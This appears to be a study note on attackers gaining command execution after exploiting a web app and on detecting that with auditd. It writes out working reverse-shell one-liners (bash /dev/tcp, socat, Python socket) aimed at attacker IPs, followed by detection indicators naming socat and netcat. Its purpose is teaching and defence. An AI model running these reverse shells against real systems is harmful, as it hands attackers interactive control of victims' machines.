# Execution - Command and Scripting Interpreter

## Command Execution

### Initial Access via Exploitation

When Initial Access happens via a web vulnerability or exploit, attackers establish convenient shell access:

```bash
# Limited execution via vulnerable app
/opt/trypingme/app.py → shell with restrictions

# Attacker limitation:
# - Buggy output
# - Execution delays
# - Timeouts
# - Rate limits
# - Network restrictions
```

### Reverse Shells

Solution: Establish reverse shell from victim to attacker

```bash
# Bash reverse shell
bash -i >& /dev/tcp/10.10.10.10/1337 0>&1

# Socat alternative
socat TCP:10.20.20.20:2525 EXEC:'bash',pty,stderr,setsid,sigint,sane

# Python alternative
python3 -c '[...] s.connect(("10.30.30.30",80));pty.spawn("bash")'
```

## Detection

### Auditd - Reverse Shell

```bash
# Find socat command
ausearch -i -x socat
# Output: ppid=27806 pid=27808 uid=serviceuser

# Trace parent process
ausearch -i --pid 27806
# Output: /bin/sh -c "socat TCP:10.20.20.20:2525 EXEC:'bash'"
# This shows attacker triggered it via shell

# Find origin
ausearch -i --pid 27796
# Output: /usr/bin/python3 /opt/trypingme/main.py
# = Web application was compromised!
```

### Detection Indicators

✅ Socat, netcat, bash connections to external IPs  
✅ Python network operations (socket.connect)  
✅ Perl/Ruby network code execution  
✅ Parent process is web service (nginx, apache, python app)  
✅ UID is service account (www-data, apache, nginx)  

## Attack Chain

```
Web Vulnerability Exploited
  ↓
Command Injection/RCE
  ↓
Limited shell established
  ↓
Reverse shell to attacker
  ↓
Full interactive shell for attacker
  ↓
Discovery and post-exploitation
```

